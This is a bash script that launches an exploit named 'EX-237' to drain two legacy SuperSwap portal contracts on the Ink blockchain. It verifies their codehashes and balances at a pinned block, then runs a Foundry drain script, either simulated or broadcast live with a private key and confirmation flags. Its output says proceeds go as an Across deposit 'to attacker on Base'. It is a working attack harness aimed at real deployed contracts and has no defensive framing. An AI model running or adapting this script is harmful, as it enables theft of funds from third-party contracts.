#!/usr/bin/env bash
# EX-237 SuperSwap Ink legacy portal drain — Ink (chain id 57073).
# NO-GO dust package (gross max ~$0.11, <$5). Default dry-run simulation at pin 65094680.
# Broadcast requires --broadcast, CONFIRM_BROADCAST=YES_DRAIN_EX237,
# ACKNOWLEDGE_NO_GO=YES_ACCEPT_SUB5_DUST, RPC_URL and PRIVATE_KEY.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

WETH=0x4200000000000000000000000000000000000006
PORTAL_8763=0x8763Be3Fb81DBA2e6773Ca7447d94AdB23161E6e
PORTAL_51D3=0x51d3f0ecd9fd194eB3cF3aB177241AfEcE4d5494
EXPECTED_8763_CODEHASH=0xa5af922eb1ba8976c2589dee67dde764080044221231a7784f1f3a6265d79149
EXPECTED_51D3_CODEHASH=0x0719129479d28a8fe69ac3c2e718ec147e3c0facc14c97abe94c53a8e6b4ef7a
PIN_BLOCK="${PIN_BLOCK:-65094680}"
ATTACK_PATH="${ATTACK_PATH:-51d3}"

abort(){ echo "ABORT: $*" >&2; exit 1; }

if [[ "$MODE" == "--dry-run" ]]; then
  RPC_URL="${RPC_URL:-https://rpc-qnd.inkonchain.com}"
else
  : "${RPC_URL:?set RPC_URL to an Ink mainnet RPC}"
fi

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "57073" ]] || abort "chain id $CHAIN_ID != 57073 (Ink)"

if [[ "$MODE" == "--dry-run" ]]; then
  BLOCK_ARGS=(--block "$PIN_BLOCK")
else
  BLOCK_ARGS=()
fi

CODE_8763="$(cast keccak "$(cast code "$PORTAL_8763" --rpc-url "$RPC_URL" "${BLOCK_ARGS[@]}")")"
CODE_51D3="$(cast keccak "$(cast code "$PORTAL_51D3" --rpc-url "$RPC_URL" "${BLOCK_ARGS[@]}")")"
[[ "$CODE_8763" == "$EXPECTED_8763_CODEHASH" ]] || abort "0x8763 codehash $CODE_8763 != $EXPECTED_8763_CODEHASH"
[[ "$CODE_51D3" == "$EXPECTED_51D3_CODEHASH" ]] || abort "0x51d3 codehash $CODE_51D3 != $EXPECTED_51D3_CODEHASH"

WETH_8763="$(cast call "$WETH" 'balanceOf(address)(uint256)' "$PORTAL_8763" --rpc-url "$RPC_URL" "${BLOCK_ARGS[@]}" | awk '{print $1}')"
ETH_51D3="$(cast balance "$PORTAL_51D3" --rpc-url "$RPC_URL" "${BLOCK_ARGS[@]}")"
echo "EX-237 preflight chain=$CHAIN_ID block=$PIN_BLOCK pin_or_live"
echo "PORTAL_8763_WETH_wei=$WETH_8763 (dossier value 999681582479183 was drained at block 64914940)"
echo "PORTAL_51D3_ETH_wei=$ETH_51D3"
echo "WARNING: NO-GO dust package — max gross ~0.00006986 ETH (~\$0.107) plus 0x8763 already drained; do not expect profit."

if [[ "$ATTACK_PATH" == "51d3" ]]; then
  [[ "$ETH_51D3" -gt 0 ]] || abort "0x51d3 portal ETH balance is 0"
elif [[ "$ATTACK_PATH" == "8763" ]]; then
  [[ "$WETH_8763" -gt 0 ]] || abort "0x8763 WETH balance is 0 (already drained at block 64914940)"
else
  abort "ATTACK_PATH must be 51d3 or 8763"
fi

if [[ "$MODE" == "--dry-run" ]]; then
  echo "=== EX-237 DRY RUN: simulation only, no transaction broadcast (path=$ATTACK_PATH) ==="
  PRIVATE_KEY="${PRIVATE_KEY:-$(printf '0x%064x' 31337)}"
  export PRIVATE_KEY
  DRY_RUN=true RPC_URL="$RPC_URL" ATTACK_PATH="$ATTACK_PATH" \
    forge script script/EX237Drain.s.sol:EX237Drain \
    --fork-url "$RPC_URL" --fork-block-number "$PIN_BLOCK" -vv
  echo "=== EX-237 DRY RUN COMPLETE: no transaction signed or broadcast ==="
  exit 0
fi

[[ "${CONFIRM_BROADCAST:-}" == "YES_DRAIN_EX237" ]] || abort "set CONFIRM_BROADCAST=YES_DRAIN_EX237 to authorize broadcast"
[[ "${ACKNOWLEDGE_NO_GO:-}" == "YES_ACCEPT_SUB5_DUST" ]] || abort "set ACKNOWLEDGE_NO_GO=YES_ACCEPT_SUB5_DUST (NO-GO dust package)"
[[ -n "${PRIVATE_KEY:-}" ]] || abort "PRIVATE_KEY env required for broadcast (never put it in a file)"
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-$RPC_URL}"
BCHAIN="$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")"
[[ "$BCHAIN" == "57073" ]] || abort "broadcast RPC chain id $BCHAIN != 57073"

echo "=== EX-237 BROADCAST (NO-GO dust; path=$ATTACK_PATH) ==="
DRY_RUN=false RPC_URL="$RPC_URL" ATTACK_PATH="$ATTACK_PATH" \
  forge script script/EX237Drain.s.sol:EX237Drain \
  --rpc-url "$BROADCAST_RPC_URL" --broadcast -vvvv
echo "Broadcast submitted. Expected result is sub-\$5 dust (0x51d3: small Across deposit to attacker on Base; 0x8763 would revert if already drained)."
